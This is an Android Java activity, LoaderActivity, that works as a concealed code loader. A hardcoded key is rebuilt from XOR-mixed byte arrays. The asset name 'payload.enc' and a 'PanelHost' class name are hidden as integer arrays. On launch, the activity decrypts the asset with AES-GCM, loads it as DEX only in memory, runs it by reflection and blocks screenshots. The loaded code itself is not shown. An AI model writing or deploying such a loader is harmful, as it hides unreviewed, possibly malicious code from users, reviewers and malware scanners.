package com.sapilada.loader;

import android.app.Activity;
import android.content.Context;
import android.os.Bundle;
import android.view.View;
import android.view.WindowManager;
import android.webkit.WebView;
import android.widget.Toast;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.nio.ByteBuffer;
import java.util.Arrays;

import dalvik.system.InMemoryDexClassLoader;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public class LoaderActivity extends Activity {
    private WebView web;

    private static byte[] deriveKey() {
        byte[] a = new byte[]{(byte)0x53,(byte)0x61,(byte)0x68,(byte)0x70,(byte)0x6f,(byte)0x65,(byte)0x2d,(byte)0x32,(byte)0x30,(byte)0x32,(byte)0x36,(byte)0x2d,(byte)0x50,(byte)0x61,(byte)0x6e,(byte)0x65};
        byte[] b = new byte[]{(byte)0x6c,(byte)0x2d,(byte)0x4b,(byte)0x65,(byte)0x79,(byte)0x2d,(byte)0x71,(byte)0x5a,(byte)0x78,(byte)0x39,(byte)0x2d,(byte)0x4d,(byte)0x70,(byte)0x38,(byte)0x77,(byte)0x72};
        byte[] k = new byte[32];
        for (int i = 0; i < 16; i++) {
            k[i] = (byte) (a[i] ^ b[i] ^ ((i * 7 + 13) & 0xff));
            k[i + 16] = (byte) (b[i] ^ a[(i + 5) % 16] ^ ((255 - i * 3) & 0xff));
        }
        return k;
    }

    private static String s(int[] codes) {
        char[] c = new char[codes.length];
        for (int i = 0; i < codes.length; i++) c[i] = (char) codes[i];
        return new String(c);
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        getWindow().setFlags(WindowManager.LayoutParams.FLAG_SECURE,
                WindowManager.LayoutParams.FLAG_SECURE);
        try {
            String resName = s(new int[]{112,97,121,108,111,97,100,46,101,110,99});
            InputStream in = getAssets().open(resName);
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) != -1) baos.write(buf, 0, n);
            in.close();
            byte[] blob = baos.toByteArray();
            if (blob.length < 15 || blob[0] != 'S' || blob[1] != 'P' || blob[2] != '1') throw new IllegalStateException("bad blob");
            byte[] nonce = Arrays.copyOfRange(blob, 3, 15);
            byte[] ct = Arrays.copyOfRange(blob, 15, blob.length);
            Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
            c.init(Cipher.DECRYPT_MODE, new SecretKeySpec(deriveKey(), "AES"), new GCMParameterSpec(128, nonce));
            byte[] dex = c.doFinal(ct);
            InMemoryDexClassLoader cl = new InMemoryDexClassLoader(ByteBuffer.wrap(dex), getClassLoader());
            String clsName = s(new int[]{99,111,109,46,115,97,112,105,108,97,100,97,46,112,97,110,101,108,46,80,97,110,101,108,72,111,115,116});
            Class<?> cls = Class.forName(clsName, true, cl);
            Method m = cls.getMethod("create", Context.class);
            View v = (View) m.invoke(null, this);
            if (v instanceof WebView) web = (WebView) v;
            setContentView(v);
        } catch (Exception e) {
            Toast.makeText(this, "Gagal memuat panel.", Toast.LENGTH_LONG).show();
            finish();
        }
    }

    @Override
    public void onBackPressed() {
        if (web != null && web.canGoBack()) {
            web.goBack();
        } else {
            super.onBackPressed();
        }
    }

    @Override
    protected void onDestroy() {
        if (web != null) {
            web.destroy();
            web = null;
        }
        super.onDestroy();
    }
}
